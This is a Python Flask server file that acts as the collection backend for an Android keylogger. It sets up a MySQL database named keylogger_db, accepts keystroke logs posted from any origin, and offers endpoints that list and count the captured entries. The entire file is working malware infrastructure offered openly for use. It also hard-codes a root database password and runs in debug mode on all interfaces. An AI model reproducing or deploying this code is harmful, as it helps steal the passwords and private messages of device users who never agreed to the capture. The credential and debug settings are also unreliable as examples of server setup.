# server.py
from flask import Flask, request, jsonify
import pymysql
from flask_cors import CORS

app = Flask(__name__)
CORS(app)

DB_CONFIG = dict(
    host="127.0.0.1",      # use 0.0.0.0 if binding externally
    port=3306,
    user="root",
    password="paras123",
    database="keylogger_db",
    charset="utf8mb4",
    cursorclass=pymysql.cursors.DictCursor,
)

def get_conn():
    return pymysql.connect(**DB_CONFIG)

def ensure_schema():
    """Create database and key_logs table if they do not exist."""
    try:
        base_cfg = {k: v for k, v in DB_CONFIG.items() if k != "database"}
        # Ensure database exists
        with pymysql.connect(**base_cfg, autocommit=True) as conn:
            with conn.cursor() as cur:
                cur.execute("CREATE DATABASE IF NOT EXISTS `keylogger_db`")
        # Ensure table exists
        with get_conn() as conn, conn.cursor() as cur:
            cur.execute(
                """
                CREATE TABLE IF NOT EXISTS key_logs (
                  id INT AUTO_INCREMENT PRIMARY KEY,
                  log_content TEXT NOT NULL,
                  timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                  device_id VARCHAR(255),
                  app_name VARCHAR(255)
                )
                """
            )
            conn.commit()
        print("[ensure_schema] Database and table ensured")
    except Exception as e:
        print(f"[ensure_schema] Error: {e}")
        raise

@app.route("/check_db", methods=["GET"]) 
def check_db():
    try:
        ensure_schema()
        with get_conn() as conn, conn.cursor() as cur:
            cur.execute("SELECT 1")
        return jsonify(success=True, message="MySQL reachable"), 200
    except Exception as e:
        return jsonify(success=False, message=str(e)), 500

@app.route("/save_logs", methods=["POST", "OPTIONS"]) 
def save_logs():
    # Handle CORS preflight
    if request.method == "OPTIONS":
        return ("", 204, {
            "Access-Control-Allow-Origin": "*",
            "Access-Control-Allow-Methods": "POST, OPTIONS",
            "Access-Control-Allow-Headers": "Content-Type"
        })
    data = request.get_json(silent=True) or {}
    log_content = data.get("log_content", "").strip()
    if not log_content:
        return jsonify(success=False, message="log_content required"), 400

    try:
        ensure_schema()
        with get_conn() as conn, conn.cursor() as cur:
            # Debug: print incoming payload size
            print(f"[save_logs] Received payload length: {len(log_content)}")
            cur.execute(
                "INSERT INTO key_logs (log_content, device_id, app_name) VALUES (%s, %s, %s)",
                (log_content, "AndroidDevice", "Keylogger App"),
            )
            conn.commit()
            print("[save_logs] Insert committed")
        return jsonify(success=True, message="Saved"), 200
    except Exception as e:
        print(f"[save_logs] Error: {e}")
        return jsonify(success=False, message=str(e)), 500

@app.route("/logs", methods=["GET"]) 
def get_logs():
    """Return the most recent logs (default 20). Use ?limit=50 to change."""
    try:
        limit = request.args.get("limit", default=20, type=int)
        limit = max(1, min(limit, 200))  # clamp 1..200
        with get_conn() as conn, conn.cursor() as cur:
            cur.execute(
                "SELECT id, log_content, timestamp, device_id, app_name FROM key_logs ORDER BY id DESC LIMIT %s",
                (limit,)
            )
            rows = cur.fetchall()
        return jsonify(success=True, data=rows), 200
    except Exception as e:
        print(f"[get_logs] Error: {e}")
        return jsonify(success=False, message=str(e)), 500

@app.route("/count", methods=["GET"]) 
def get_count():
    """Return total number of rows in key_logs."""
    try:
        with get_conn() as conn, conn.cursor() as cur:
            cur.execute("SELECT COUNT(*) AS cnt FROM key_logs")
            row = cur.fetchone()
        return jsonify(success=True, count=row["cnt"] if isinstance(row, dict) else row[0]), 200
    except Exception as e:
        print(f"[get_count] Error: {e}")
        return jsonify(success=False, message=str(e)), 500

if __name__ == "__main__":
    # For emulator, your app should call http://10.0.2.2:5001
    app.run(host="0.0.0.0", port=5001, debug=True)